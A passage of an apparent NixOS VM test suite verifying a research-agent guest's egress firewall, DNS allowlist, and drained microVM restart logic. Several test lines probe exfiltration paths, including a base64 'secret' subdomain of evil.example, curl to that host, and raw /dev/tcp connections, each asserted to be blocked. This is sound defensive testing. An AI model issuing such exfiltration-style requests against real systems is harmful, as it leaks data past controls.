    assert "192.168.1.10" in egress_set(), "resolved edge address must be in the egress set"

    # 4. Unlisted names never leave the guest as DNS. Control first: the
    #    upstream itself WOULD answer evil.example, so the NXDOMAIN below
    #    is the agent's resolver refusing to forward, not the upstream.
    upstream.succeed("dig +short @127.0.0.1 evil.example | grep -qx 192.168.1.12")
    for name in ["exfil-test.example.com", "c2VjcmV0.evil.example"]:
        agent.fail(f"getent ahostsv4 {name}")
        for qtype in ["A", "AAAA"]:
            status = agent.succeed(
                f"dig +time=3 +tries=1 @127.0.0.1 {name} {qtype} | grep -o 'status: [A-Z]*'"
            ).strip()
            assert status == "status: NXDOMAIN", f"{name} {qtype}: {status!r}"
    # Reverse lookup of an address /etc/hosts doesn't name (dnsmasq
    # answers the test nodes' own addresses from /etc/hosts, locally).
    status = agent.succeed(
        "dig +time=3 +tries=1 @127.0.0.1 -x 203.0.113.7 | grep -o 'status: [A-Z]*'"
    ).strip()
    assert status == "status: NXDOMAIN", f"PTR 203.0.113.7: {status!r}"
    upstream_log = upstream.succeed("journalctl -u dnsmasq.service --no-pager")
    # Positive control: the log does record what the agent forwarded.
    assert "query[A] api.ebay.com from" in upstream_log, "upstream query log not working"
    for leaked in ["exfil-test", "c2VjcmV0", "7.113.0.203.in-addr.arpa"]:
        assert leaked not in upstream_log, f"{leaked!r} reached the upstream resolver"
    # And the firewall still holds for the unlisted name's address even
    # if the agent already knows it.
    upstream.succeed("curl -sS -m 5 -o /dev/null http://192.168.1.12:443/")
    agent.fail(
        "curl -sS -m 5 -o /dev/null --resolve evil.example:443:192.168.1.12 "
        "http://evil.example:443/"
    )

    # 5. Port 53 is open only towards the configured upstream resolver,
    #    and only for dnsmasq. upstream's dnsmasq listens on every
    #    address, so .12:53 accepts TCP from an unfiltered node (workstation,
    #    same vlan) — not from the agent. A root process on the agent
    #    asking the upstream directly (skipping dnsmasq's name filter)
    #    gets no answer, even for an allowlisted name.
    workstation.succeed("timeout 6 bash -c 'exec 3<>/dev/tcp/192.168.1.12/53'")
    agent.fail("timeout 6 bash -c 'exec 3<>/dev/tcp/192.168.1.12/53'")
    agent.fail("dig +time=2 +tries=1 @${nodes.upstream.networking.primaryIPAddress} api.ebay.com")
    agent.fail("dig +tcp +time=2 +tries=1 @${nodes.upstream.networking.primaryIPAddress} api.ebay.com")

    # 6. Expand step of the egress-broker switchover (research-agent
    #    docs/egress-broker.md §12.1): the guest reaches the broker's port
    #    on the SLIRP gateway (10.0.2.2:8124) AND still the scraper's
    #    (:8123) — MCP processes started on the old code keep talking to
    #    the scraper directly until the contract step. In prod 10.0.2.2 is
    #    host loopback; upstream plays it here with a listener on both
    #    ports. Each test node also has its OWN QEMU SLIRP NIC on eth0 in
    #    the same 10.0.2.0/24; take it down so 10.0.2.x is reached over
    #    the test vlan (eth1), or the checks fail for routing reasons.
    for m in (agent, upstream):
        m.succeed("ip link set eth0 down")
    upstream.succeed(
        "mkdir -p /srv/gw && echo gw-ok > /srv/gw/index.html",
        "systemd-run --unit=fake-broker ${pkgs.python3}/bin/python3 -m http.server 8124 --bind 10.0.2.2 --directory /srv/gw",
        "systemd-run --unit=fake-scraper ${pkgs.python3}/bin/python3 -m http.server 8123 --bind 10.0.2.2 --directory /srv/gw",
        "systemd-run --unit=fake-other ${pkgs.python3}/bin/python3 -m http.server 8125 --bind 10.0.2.2 --directory /srv/gw",
    )
    agent.succeed("ip addr replace 10.0.2.16/24 dev eth1")
    agent.succeed("ip route get 10.0.2.2 | grep -q 'dev eth1'")
    for port in (8123, 8124, 8125):
        upstream.wait_until_succeeds(f"${pkgs.curl}/bin/curl -sSf -m 2 http://10.0.2.2:{port}/")
    for port in (8123, 8124):
        out = agent.succeed(f"curl -sS -m 5 http://10.0.2.2:{port}/")
        assert out.strip() == "gw-ok", f"agent cannot reach gateway :{port}: {out!r}"
    # Control: the gateway is not wide open, only those two ports.
    agent.fail("curl -sS -m 5 -o /dev/null http://10.0.2.2:8125/")

    # 7. The keyed API hosts stay resolvable through the expand step: old
    #    code still calls them from the guest. (The contract step removes
    #    them; its lane asserts NXDOMAIN.)
    agent.succeed("getent ahostsv4 api.exa.ai")

    final = egress_set()
    print("[diag] set after test:\n" + final)
    assert "192.168.1.12" not in final, "unlisted name's address leaked into the egress set"

    # ---------------------------------------------------------------
    # scraper guest egress, at runtime (nodes scraper + upstream).
    # In prod 10.0.2.2 is SLIRP's gateway = the HOST's loopback; any new
    # connection there let rendered pages reach host-local services.
    # ---------------------------------------------------------------
    scraper.start()
    scraper.wait_for_unit("multi-user.target")
    scraper.wait_for_unit("fake-scraper-api.service")
    scraper.wait_for_open_port(8000)

    # Test VMs carry their OWN QEMU SLIRP NIC on eth0, in the same
    # 10.0.2.0/24 the scraper guest's rules name. Take it down on both
    # nodes so 10.0.2.x is reached over the test vlan (eth1), where
    # upstream plays SLIRP's gateway/DNS. Without this the 10.0.2.x checks
    # below would fail for routing reasons and prove nothing.
    for m in (scraper, upstream):
        m.succeed("ip link set eth0 down")
    scraper.succeed("ip route get 10.0.2.2 | grep -q 'dev eth1'")

    def scraper_get(url):
        return scraper.execute(f"curl -sS -m 5 -o /dev/null -w '%{{http_code}}' {url}")

    # Positive control first: the same listener on a non-private address
    # is reachable, so the failures below are the policy, not the network.
    rc, code = scraper_get("http://203.0.113.10:443/")
    assert rc == 0 and code == "200", f"public egress broken: rc={rc} code={code!r}"

    # Host gateway and private ranges: refused, whatever the port.
    for url in ["http://10.0.2.2:443/", "http://10.0.2.2:8123/",
                "http://192.168.1.10:443/"]:
        rc, code = scraper_get(url)
        assert rc != 0, f"scraper reached {url} (code {code!r}) — guest egress must refuse it"

    # SLIRP's DNS port stays reachable (the scraper resolves every URL it
    # renders) — and only that port: upstream also listens on :443 at
    # the same address, which must stay refused.
    scraper.succeed("timeout 6 bash -c 'exec 3<>/dev/tcp/10.0.2.3/53'")
    scraper.fail("timeout 6 bash -c 'exec 3<>/dev/tcp/10.0.2.3/443'")

    # IPv6. The guest sets enableIPv6 = false, yet live its SLIRP NIC still
    # carries fec0::/64 from SLIRP's RA (networkd re-enables v6 per link),
    # and SLIRP maps fec0::2 to the HOST's ::1 exactly as 10.0.2.2 maps to
    # 127.0.0.1 (measured 2026-10-03: a canary on host [::1] was served to
    # the guest, and a page WebSocket to ws://[fec0::2] reached it past the
    # Python request guard). Reproduce that link state here: v6 on eth1
    # only, SLIRP's v6 gateway played by upstream.
    upstream.succeed(
        "sysctl -w net.ipv6.conf.eth1.disable_ipv6=0",
        "ip -6 addr add fec0::2/64 dev eth1 nodad",
        "systemd-run --unit=v6-gateway ${pkgs.python3}/bin/python3 -m http.server 8443 --bind fec0::2 --directory /srv/cdn",
    )
    scraper.succeed(
        "sysctl -w net.ipv6.conf.eth1.disable_ipv6=0",
        "ip -6 addr add fec0::15/64 dev eth1 nodad",
    )
    upstream.wait_until_succeeds("ss -ltn | grep -q '\\[fec0::2\\]:8443'")
    rc, code = scraper_get("-g http://[fec0::2]:8443/")
    assert rc != 0, f"scraper reached the v6 host gateway (code {code!r}) — guest egress must refuse IPv6"

    # Inbound still works: the host's hostfwd arrives from 10.0.2.2, and
    # replies on that connection must not be caught by the output drop.
    out = upstream.succeed("curl -sS -m 5 --interface 10.0.2.2 http://10.0.2.15:8000/")
    assert out.strip() == "api-ok", f"inbound API via gateway broken: {out!r}"

    counters = scraper.succeed("nft list table inet scraper-egress")
    print("[diag] scraper-egress:\n" + counters)
    assert "packets 0 " not in counters, "reject rule never matched — test exercised nothing"

    # Non-vacuity: with the chain emptied, the very same gateway URL is
    # reachable — so the refusals above were the policy, not the network.
    scraper.succeed("nft flush chain inet scraper-egress output")
    rc, code = scraper_get("http://10.0.2.2:443/")
    assert rc == 0 and code == "200", f"control: gateway unreachable even without policy: rc={rc} code={code!r}"
    rc, code = scraper_get("-g http://[fec0::2]:8443/")
    assert rc == 0 and code == "200", f"control: v6 gateway unreachable even without policy: rc={rc} code={code!r}"

    # ===============================================================
    # Egress-broker switchover, expand step (research-agent
    # docs/egress-broker.md §12.1-§12.3), on the host node.
    # ===============================================================
    import json, re, shlex

    LOCKS = "/home/jonathan/.cache/research-agent"
    SLOTS = 2  # researchAgent.slots default; tmpfiles and the roll read the same option

    def unit_state(unit):
        return workstation.succeed(f"systemctl show -P ActiveState {unit}").strip()

    def wait_state(unit, want, timeout=120):
        workstation.wait_until_succeeds(
            f"test \"$(systemctl show -P ActiveState {unit})\" = {want}", timeout=timeout
        )

    def as_jonathan(cmd):
        return f"runuser -u jonathan -- {cmd}"

    def slot_free(i):
        # Non-blocking flock as the MCP would take it: 0 = free.
        return workstation.execute(as_jonathan(f"flock -n -x {LOCKS}/agent.lock.{i} true"))[0] == 0

    # --- Slot files: created by jonathan's tmpfiles rule, never by root.
    # The MCP opens them O_CREAT|O_RDWR 0600 (research-agent
    # mcp_server/server.py); a root-created one makes that open EACCES and
    # fails every research call.
    for i in range(SLOTS):
        st = workstation.succeed(f"stat -c '%a %U' {LOCKS}/agent.lock.{i}").strip()
        assert st == "600 jonathan", f"agent.lock.{i}: expected '600 jonathan', got {st!r}"
        workstation.succeed(as_jonathan(
            "${pkgs.python3}/bin/python3 -c "
            f"\"import os; os.close(os.open('{LOCKS}/agent.lock.{i}', os.O_CREAT | os.O_RDWR | os.O_CLOEXEC, 0o600))\""
        ))
    st = workstation.succeed(f"stat -c '%U' {LOCKS} /home/jonathan/.cache").split()
    assert st == ["jonathan", "jonathan"], f"slot dir chain must stay jonathan's: {st}"

    # --- The era file the new MCP reads first (§12.4): transition era.
    # The MCP server reads the era with O_NOFOLLOW (research-agent
    # mcp_server/server.py `_read_small`): a symlink reads as
    # `era-unreadable` and fails EVERY dial closed. `cat` follows links,
    # so it alone would agree with a /etc/static symlink.
    workstation.succeed("test -f /etc/research-agent/egress-era && test ! -L /etc/research-agent/egress-era")
    era = workstation.succeed("cat /etc/research-agent/egress-era").strip()
    assert era == "legacy-ok", f"egress-era must be legacy-ok in the expand step, got {era!r}"

    # --- The microVMs are never restarted by a switch; the roll does it.
    for vm in ("research-agent", "scraper"):
        rif = workstation.succeed(
            f"systemctl cat microvm@{vm}.service | sed -n 's/^X-RestartIfChanged=//p' | tail -1"
        ).strip()
        assert rif.endswith("false"), f"microvm@{vm}: X-RestartIfChanged must be false, got {rif!r}"

    # ---------------------------------------------------------------
    # Drained roll, scraper instance, against a fake scraper VM.
    # ---------------------------------------------------------------
    # The watchdog timers would restart the fakes (they serve no sshd on
    # 2225); the watchdog is driven by hand below.
    workstation.succeed("systemctl stop scraper-healthcheck.timer research-agent-healthcheck.timer")
    workstation.succeed(
        "mkdir -p /run/fake-scraper /run/fake-vm",
        "chmod 0777 /run/fake-scraper /run/fake-vm",
        "echo '{\"${openSessionsKey}\": 0, \"${pendingArtifactsKey}\": 0}' > /run/fake-scraper/counters.json",
    )
    for vm, fake in (("scraper", "${fakeScraperVm}"), ("research-agent", "${fakeResearchVm}")):
        workstation.succeed(
            f"mkdir -p /run/systemd/system/microvm@{vm}.service.d /run/systemd/system/microvm-virtiofsd@{vm}.service.d",
            f"cp ${fakeVmDropin "FAKE"} /run/systemd/system/microvm@{vm}.service.d/fake.conf",
            f"sed -i 's|FAKE|{fake}|' /run/systemd/system/microvm@{vm}.service.d/fake.conf",
            f"cp ${noopDropin} /run/systemd/system/microvm-virtiofsd@{vm}.service.d/noop.conf",
        )
    workstation.succeed("systemctl daemon-reload")

    def boots(vm):
        f = "/run/fake-scraper/boots" if vm == "scraper" else "/run/fake-vm/boots"
        return int(workstation.succeed(f"cat {f} 2>/dev/null | wc -l").strip())

    def roll_journal(vm):
        return workstation.succeed(f"journalctl -u research-vm-roll@{vm}.service --no-pager -o cat")

    def last_ts_roll(vm, text):
        # Epoch seconds of the roll's last journal line holding `text`.
        ts = workstation.succeed(
            f"journalctl -u research-vm-roll@{vm}.service --no-pager -o short-unix "
            f"| grep -F -- {shlex.quote(text)} | tail -n 1 | cut -d' ' -f1"
        ).strip()
        assert ts, f"no {text!r} in research-vm-roll@{vm}'s journal"
        return float(ts)

    def run_roll(vm, timeout=180):
        # Path units may already have started it; either way wait for a
        # finished run (Type=exec: active while it works).
        workstation.succeed(f"systemctl start research-vm-roll@{vm}.service")
        wait_state(f"research-vm-roll@{vm}.service", "inactive", timeout)

    def set_counters(sessions, pending):
        workstation.succeed(
            f"echo '{{\"${openSessionsKey}\": {sessions}, \"${pendingArtifactsKey}\": {pending}}}' > /run/fake-scraper/counters.json"
        )

    def pend(vm):
        # A guest that does not run `current` (a start outside the roll
        # would do it): `booted` re-pointed away; the change to the state
        # directory is what the path unit watches.
        workstation.succeed(f"ln -sfn /var/empty /var/lib/microvms/{vm}/booted")

    GCROOT = "/nix/var/nix/gcroots/research-vm-{}-booted-src"

    def gcroot(vm):
        return workstation.succeed(f"readlink {GCROOT.format(vm)} || true").strip()

    def scraper_health():
        return json.loads(workstation.succeed("${pkgs.curl}/bin/curl -sf -m 5 http://127.0.0.1:8123/health"))

    workstation.succeed("systemctl start microvm@scraper.service")
    workstation.wait_until_succeeds("${pkgs.curl}/bin/curl -sf -m 2 http://127.0.0.1:8123/health")
    assert boots("scraper") == 1

    # 1. Nothing to do: next == current == booted.
    run_roll("scraper")
    assert boots("scraper") == 1, "roll restarted a scraper that runs current code"
    assert "not needed: next == current == booted" in roll_journal("scraper"), roll_journal("scraper")
    # Every run pins the source the booted guest mounts (its share is
    # <src>/scraper; the root names the store path, src).
    assert gcroot("scraper") == pinned, f"scraper booted-src GC root: {gcroot('scraper')!r}, want {pinned!r}"
    workstation.succeed(f"nix-store -q --roots {pinned} | grep -qF {GCROOT.format('scraper')}")

    # 2. A slot file root cannot use as jonathan's: the roll reports a
    #    configuration error and never creates the file (a root-owned
    #    0600 slot file would EACCES every MCP open).
    # The notification is cleared before the trigger: a roll the path unit
    # starts may write it at once, and the start below is then a no-op.
    workstation.succeed(f"mv {LOCKS}/agent.lock.1 {LOCKS}/aside")
    workstation.succeed("rm -f /run/microvm-healthcheck-notify/roll-scraper")
    pend("scraper")
    workstation.execute("systemctl start research-vm-roll@scraper.service")
    workstation.wait_until_succeeds(
        "systemctl show -P Result research-vm-roll@scraper.service | grep -qx exit-code"
    )
    workstation.fail(f"test -e {LOCKS}/agent.lock.1")
    assert boots("scraper") == 1, "roll restarted without holding every slot"
    assert slot_free(0), "a failed roll must not keep slot 0"
    workstation.succeed("test -s /run/microvm-healthcheck-notify/roll-scraper")
    assert "agent.lock.1" in roll_journal("scraper")
    workstation.succeed(f"mv {LOCKS}/aside {LOCKS}/agent.lock.1")
    workstation.succeed("systemctl reset-failed research-vm-roll@scraper.service")

    # 3. A busy slot is waited for holding NO slot (probe first: the
    #    others keep serving calls), and the scraper restarts only once its
    #    own /health reports idle. While it is not idle, the roll waits at
    #    most scraperQuietSeconds (10 s here), then releases every slot and
    #    EXITS 0 (deferred); the retry timer tries again later.
    def deferrals():
        return int(workstation.succeed(
            "journalctl -u research-vm-roll@scraper.service -o cat | grep -c 'deferred; every slot released' || true"
        ).strip())

    def assert_deferred(before, why):
        workstation.wait_until_succeeds(
            f"test $(journalctl -u research-vm-roll@scraper.service -o cat | grep -c 'deferred; every slot released') -gt {before}",
            timeout=60,
        )
        wait_state("research-vm-roll@scraper.service", "inactive", 30)
        res = workstation.succeed("systemctl show -P Result research-vm-roll@scraper.service").strip()
        assert res == "success", f"{why}: a deferral must exit 0, got {res}"
        # Another process takes every slot at once: nothing is held.
        assert slot_free(0) and slot_free(1), f"{why}: a deferred roll must give every slot back"
        workstation.succeed("test ! -e /run/research-agent/rolling")
        t = workstation.succeed("systemctl show -P ActiveState research-vm-roll-retry-scraper.timer").strip()
        assert t == "active", f"{why}: the retry timer must be armed, got {t}"

    set_counters(1, 0)
    workstation.succeed(
        "systemd-run --uid=jonathan --unit=hold-slot-1 "
        f"flock -x {LOCKS}/agent.lock.1 /run/current-system/sw/bin/sleep infinity"
    )
    workstation.wait_until_fails(as_jonathan(f"flock -n -x {LOCKS}/agent.lock.1 true"))
    workstation.succeed("systemctl start research-vm-roll@scraper.service")
    workstation.wait_until_succeeds("journalctl -u research-vm-roll@scraper.service -o cat | grep -q 'waiting for slot 1'")
    assert slot_free(0), "roll must hold no slot while it waits for slot 1 (slot 0 keeps serving)"
    workstation.succeed("test ! -e /run/research-agent/rolling")
    before = deferrals()
    workstation.succeed("systemctl stop hold-slot-1.service")
    assert_deferred(before, "open session")
    assert "not idle after 10s (busy 1 0)" in roll_journal("scraper"), roll_journal("scraper")
    assert boots("scraper") == 1, "scraper restarted while it reported an open session"
    # Becomes idle: the retry timer's next attempt restarts it, once.
    set_counters(0, 0)
    workstation.wait_until_succeeds("test $(cat /run/fake-scraper/boots | wc -l) -eq 2", timeout=60)
    wait_state("research-vm-roll@scraper.service", "inactive", 120)
    assert boots("scraper") == 2, f"expected exactly one restart, boots={boots('scraper')}"
    workstation.succeed("test ! -e /run/research-agent/rolling")
    assert slot_free(0) and slot_free(1)
    assert workstation.succeed("readlink /var/lib/microvms/scraper/current") == \
        workstation.succeed("readlink /var/lib/microvms/scraper/booted"), "the restart must boot current"
    assert gcroot("scraper") == pinned, f"GC root not re-pinned at the roll: {gcroot('scraper')!r}"

    # 4. Pending artifacts alone also keep it from restarting — and the
    #    roll never holds the slots past the cap waiting for them (a
    #    crashed run's artifacts live 1800 s, the callers' whole slot
    #    budget): /health pinned at pending_artifacts=1 → release, exit 0,
    #    twice in a row (the retry timer re-runs it), slots free between.
    set_counters(0, 1)
    before = deferrals()
    pend("scraper")
    assert_deferred(before, "pending artifact")
    assert_deferred(before + 1, "pending artifact, retry")
    assert boots("scraper") == 2, "scraper restarted over un-pulled artifacts"
    set_counters(0, 0)
    workstation.wait_until_succeeds("test $(cat /run/fake-scraper/boots | wc -l) -eq 3", timeout=60)
    wait_state("research-vm-roll@scraper.service", "inactive", 120)
    assert boots("scraper") == 3
    workstation.succeed("test ! -e /var/lib/research-vm-roll/scraper.pending-since")

    # 5. The pre-broker scraper (no counters): restarted after every slot
    #    has been held for scraperQuietSeconds, once — a re-run with
    #    booted == current does not roll it again.
    workstation.succeed("touch /run/fake-scraper/legacy")
    pend("scraper")
    run_roll("scraper")
    assert boots("scraper") == 4, f"legacy scraper not rolled, boots={boots('scraper')}"
    assert "legacy" in roll_journal("scraper")
    # ... after the whole quiet period, not at its first probe: from the
    # last slot taken to the restart. The roll counts whole seconds, so
    # 10 s can read as just over 9.
    jl = workstation.succeed(
        "journalctl -u research-vm-roll@scraper.service -o short-unix --no-pager"
    ).splitlines()
    li = max(k for k, l in enumerate(jl) if "legacy scraper (no idle counters)" in l)
    held_t = float([l for l in jl[:li] if "holding slot" in l][-1].split()[0])
    restart_t = float(next(l for l in jl[li:] if "; restarting microvm@scraper" in l).split()[0])
    assert restart_t - held_t >= 9, \
        f"legacy scraper restarted {restart_t - held_t:.1f}s after the drain, under its 10 s quiet period"
    run_roll("scraper")
    assert boots("scraper") == 4, "legacy scraper rolled twice for one change"
    workstation.succeed("rm /run/fake-scraper/legacy")

    # 6. The path unit: a re-link in the state directory starts the roll
    #    by itself.
    pend("scraper")
    workstation.wait_until_succeeds("test $(cat /run/fake-scraper/boots | wc -l) -eq 5", timeout=120)
    wait_state("research-vm-roll@scraper.service", "inactive", 60)

    # 7. A guest that does not come back: within readyTimeoutSeconds the
    #    roll keeps the marker and every slot (queued calls wait rather
    #    than dial a dead VM) and the scraper watchdog does not count the
    #    dead probe as a strike. Past the ceiling the roll gives both back,
    #    notifies and exits 1; from then on the watchdog's own logic
    #    applies. (A unit that FAILS meanwhile: the research VM below.)
    workstation.succeed("touch /run/fake-scraper/broken", "rm -f /run/microvm-healthcheck-notify/roll-scraper")
    pend("scraper")
    workstation.wait_until_succeeds("test -e /run/research-agent/rolling", timeout=120)
    workstation.wait_until_succeeds("test $(cat /run/fake-scraper/boots | wc -l) -eq 6", timeout=60)
    assert unit_state("research-vm-roll@scraper.service") == "active"
    assert not slot_free(0) and not slot_free(1), "slots must stay held while the guest is down"
    workstation.succeed("echo 0 > /run/scraper-healthcheck/fail-count")
    workstation.succeed("systemctl start scraper-healthcheck.service")
    cnt = workstation.succeed("cat /run/scraper-healthcheck/fail-count").strip()
    assert cnt == "0", f"watchdog struck during a drained roll: fail-count={cnt}"
    workstation.succeed(
        "journalctl -u scraper-healthcheck.service -o cat | grep -q 'drained roll in progress'"
    )
    assert boots("scraper") == 6, "the roll restarted the scraper more than once"
    # The ceiling: every slot and the marker back, a notification, exit 1.
    workstation.wait_until_succeeds(
        "systemctl show -P Result research-vm-roll@scraper.service | grep -qx exit-code", timeout=120
    )
    workstation.succeed("test ! -e /run/research-agent/rolling")
    assert slot_free(0) and slot_free(1), "a roll past its ceiling must give every slot back"
    workstation.succeed("test -s /run/microvm-healthcheck-notify/roll-scraper")
    assert "released every slot and the marker" in roll_journal("scraper"), roll_journal("scraper")
    # ... and not before the ceiling: readyTimeoutSeconds (60 s here) from
    # the restart, counted in whole seconds from just before it (#444 AF1RG).
    restart_t = last_ts_roll("scraper", "; restarting microvm@scraper")
    gave_t = last_ts_roll("scraper", "not ready 60s after a drained restart")
    assert gave_t - restart_t >= 59, \
        f"the roll gave the slots back {gave_t - restart_t:.1f}s after the restart, before its 60 s ceiling"
    # From here the watchdog's: with no roll running, the dead probe IS a
    # strike.
    workstation.succeed("echo 0 > /run/scraper-healthcheck/fail-count")
    workstation.succeed("systemctl start scraper-healthcheck.service")
    cnt = workstation.succeed("cat /run/scraper-healthcheck/fail-count").strip()
    assert cnt == "1", f"after the roll gave up, a failed probe must count, got {cnt}"
    # A marker without a running roll (stale, or planted by a jonathan
    # process: the dir is jonathan's) does not silence the watchdog.
    workstation.succeed(as_jonathan("touch /run/research-agent/rolling"))
    workstation.succeed("systemctl start scraper-healthcheck.service")
    cnt = workstation.succeed("cat /run/scraper-healthcheck/fail-count").strip()
    assert cnt == "2", f"a stale marker silenced the watchdog: fail-count={cnt}"
    workstation.succeed("rm /run/research-agent/rolling")
    # The marker the watchdog does read, its roll's own (root's), left
    # behind with the roll unit not running: not a roll either.
    assert unit_state("research-vm-roll@scraper.service") not in ("active", "activating")
    workstation.succeed("mkdir -p /run/research-vm-roll/scraper", "touch /run/research-vm-roll/scraper/marked")
    workstation.succeed("echo 0 > /run/scraper-healthcheck/fail-count")
    workstation.succeed("systemctl start scraper-healthcheck.service")
    cnt = workstation.succeed("cat /run/scraper-healthcheck/fail-count").strip()
    assert cnt == "1", f"a stale private mark silenced the watchdog: fail-count={cnt}"
    workstation.succeed("rm /run/research-vm-roll/scraper/marked")
    workstation.succeed("systemctl reset-failed research-vm-roll@scraper.service")
    workstation.succeed("rm /run/fake-scraper/broken", "systemctl restart microvm@scraper.service")
    workstation.wait_until_succeeds("${pkgs.curl}/bin/curl -sf -m 2 http://127.0.0.1:8123/health")
    wait_state("research-vm-roll@scraper.service", "inactive", 60)
    workstation.succeed("test ! -e /run/research-agent/rolling")
    assert slot_free(0) and slot_free(1)

    # ---------------------------------------------------------------
    # Drained roll, research-agent instance: current != booted is the
    # trigger; readiness is the guest's sshd answering for `agent`.
    # ---------------------------------------------------------------
    workstation.succeed(
        "ssh-keygen -q -t ed25519 -N ''' -f /var/lib/research-agent/vm-ssh/ssh_host_ed25519_key",
        "ssh-keygen -q -t ed25519 -N ''' -f /run/fake-vm/client",
        "cp /run/fake-vm/client.pub /run/fake-vm/authorized_keys",
    )
    keypath = "${nodes.workstation.age.secrets.research-agent-host-key.path}"
    workstation.succeed(
        f"d=$(readlink -m $(dirname {keypath})) && mkdir -p \"$d\" && "
        f"install -m 0400 /run/fake-vm/client \"$d/$(basename {keypath})\""
    )
    workstation.succeed("systemctl start microvm@research-agent.service")
    workstation.wait_until_succeeds("ssh-keyscan -t ed25519 -p 2223 127.0.0.1 | grep -q ed25519")
    STATE = "/var/lib/microvms/research-agent"
    assert workstation.succeed(f"readlink {STATE}/current") == workstation.succeed(f"readlink {STATE}/booted")
    run_roll("research-agent")
    assert boots("research-agent") == 1, "rolled a research VM whose booted == current"

    # A guest not running `current`: any change in the state directory
    # starts the roll, which restarts it once, ready-for-agent.
    workstation.succeed(f"ln -sfn /var/empty {STATE}/booted")
    workstation.succeed(f"ln -sfn $(readlink {STATE}/current) {STATE}/current")
    workstation.wait_until_succeeds("test $(cat /run/fake-vm/boots | wc -l) -eq 2", timeout=120)
    wait_state("research-vm-roll@research-agent.service", "inactive", 120)
    assert workstation.succeed(f"readlink {STATE}/current") == workstation.succeed(f"readlink {STATE}/booted")
    j = roll_journal("research-agent")
    assert "ready" in j and "released" in j, j
    assert slot_free(0) and slot_free(1)
    # The source the booted research VM mounts, pinned (the runner names it
    # with its store context dropped).
    assert gcroot("research-agent") == pinned, f"research VM booted-src GC root: {gcroot('research-agent')!r}"
    workstation.succeed(f"nix-store -q --roots {pinned} | grep -qF {GCROOT.format('research-agent')}")

    # GC roots: `current` and `booted` (tmpfiles, indirect) root the
    # runner each names, whatever the system profile still holds.
    R = workstation.succeed(f"readlink {STATE}/next").strip()
    assert workstation.succeed(f"readlink {STATE}/current").strip() == R
    roots = workstation.succeed(f"nix-store -q --roots {R}")
    for link in ("current", "booted"):
        assert f"{STATE}/{link} -> {R}" in roots, f"{link} does not root its runner: {roots}"

    # The switch's own trigger, without the path unit: a switch starts
    # microvms.target, which runs install-microvm (the re-link of `next`)
    # and then this roll, ordered after it. The path unit is new at the
    # switch that introduces it and may not watch yet. Able to fail: the
    # VM runs an alternate runner R' (a symlink farm of R: the same share
    # source at another path) as booted == current == next, the installer
    # is held 3 s, and the path unit is stopped. The roll's first run must
    # find the `next` the installer staged; ordered before it, it would
    # find nothing to do. (This node keeps install-microvm out of
    # microvms.target; a runtime drop-in restores that one want.)
    ALT = "/run/alt-research-runner"
    workstation.succeed(
        "systemctl stop research-vm-roll-research-agent.path",
        f"cp -rs {R} {ALT}",
        f"test -e {ALT}/bin/microvm-run",
        f"ln -sfn {ALT} {STATE}/current", f"ln -sfn {ALT} {STATE}/next",
        "systemctl restart microvm@research-agent.service",
    )
    workstation.wait_until_succeeds("ssh-keyscan -t ed25519 -p 2223 127.0.0.1 | grep -q ed25519")
    assert workstation.succeed(f"readlink {STATE}/booted").strip() == ALT, "precondition: the VM boots R'"
    wait_state("research-vm-roll@research-agent.service", "inactive", 60)
    workstation.succeed(
        "mkdir -p /run/systemd/system/install-microvm-research-agent.service.d",
        "printf '[Service]\\nExecStartPre=/run/current-system/sw/bin/sleep 3\\n' "
        "> /run/systemd/system/install-microvm-research-agent.service.d/zz-slow.conf",
        "mkdir -p /run/systemd/system/microvms.target.d",
        "printf '[Unit]\\nWants=install-microvm-research-agent.service\\n' "
        "> /run/systemd/system/microvms.target.d/zz-install.conf",
        "systemctl daemon-reload",
    )
    n_boots = boots("research-agent")
    t0 = workstation.succeed("date +%s").strip()
    workstation.succeed("systemctl start microvms.target")
    workstation.wait_until_succeeds(f"test $(cat /run/fake-vm/boots | wc -l) -eq {n_boots + 1}", timeout=120)
    workstation.wait_until_succeeds(f"journalctl -u research-vm-roll@research-agent.service -o cat --since @{t0} | grep -q released", timeout=120)
    needed = workstation.succeed(
        f"journalctl -u research-vm-roll@research-agent.service -o cat --since @{t0} | grep 'needed' | head -n 1"
    ).strip()
    assert needed.endswith(f"roll needed: next {R} != current {ALT}"), \
        f"the roll's first run after the switch must see the installer's next: {needed!r}"
    for link in ("next", "current", "booted"):
        got = workstation.succeed(f"readlink {STATE}/{link}").strip()
        assert got == R, f"{link} -> {got}, want {R}"
    workstation.succeed(
        "rm /run/systemd/system/install-microvm-research-agent.service.d/zz-slow.conf",
        "rm /run/systemd/system/microvms.target.d/zz-install.conf",
        "systemctl daemon-reload",
        "systemctl start research-vm-roll-research-agent.path",
    )
    wait_state("research-vm-roll@research-agent.service", "inactive", 120)

    # The research watchdog honours the marker of its own roll only.
    workstation.succeed(
        "rm -f /run/microvm-healthcheck-notify/roll-research-agent",
        "touch /run/fake-vm/broken", f"ln -sfn /var/empty {STATE}/booted",
    )
    workstation.succeed("systemctl start research-vm-roll@research-agent.service")
    workstation.wait_until_succeeds("test -e /run/research-agent/rolling", timeout=60)
    workstation.wait_until_succeeds(f"test $(cat /run/fake-vm/boots | wc -l) -eq {n_boots + 2}", timeout=60)
    workstation.succeed("echo 0 > /run/research-agent-healthcheck/fail-count")
    workstation.succeed("systemctl start research-agent-healthcheck.service")
    workstation.succeed(
        "journalctl -u research-agent-healthcheck.service -o cat | grep -q 'drained roll in progress'"
    )
    cnt = workstation.succeed("cat /run/research-agent-healthcheck/fail-count").strip()
    assert cnt == "0", f"research watchdog struck during its drained roll: {cnt}"

    # The VM the roll restarted fails for good (Restart=no through a
    # runtime drop-in, then SIGKILL): the roll does not start it again. It
    # releases every slot and the marker at once, notifies and exits 1;
    # the VM is the watchdog's.
    workstation.succeed(
        "mkdir -p /run/systemd/system/microvm@research-agent.service.d",
        "printf '[Service]\\nRestart=no\\n' > /run/systemd/system/microvm@research-agent.service.d/zz-norestart.conf",
        "systemctl daemon-reload",
    )
    roll_st = unit_state("research-vm-roll@research-agent.service")
    assert roll_st in ("active", "activating"), f"precondition: the roll must still run, got {roll_st}"
    n_boots = boots("research-agent")
    workstation.succeed("systemctl kill -s KILL microvm@research-agent.service")
    wait_state("microvm@research-agent.service", "failed", 30)
    workstation.wait_until_succeeds(
        "systemctl show -P Result research-vm-roll@research-agent.service | grep -qx exit-code", timeout=30
    )
    workstation.succeed("test ! -e /run/research-agent/rolling")
    assert slot_free(0) and slot_free(1), "a roll whose VM failed must give every slot back"
    workstation.succeed("test -s /run/microvm-healthcheck-notify/roll-research-agent")
    j = roll_journal("research-agent")
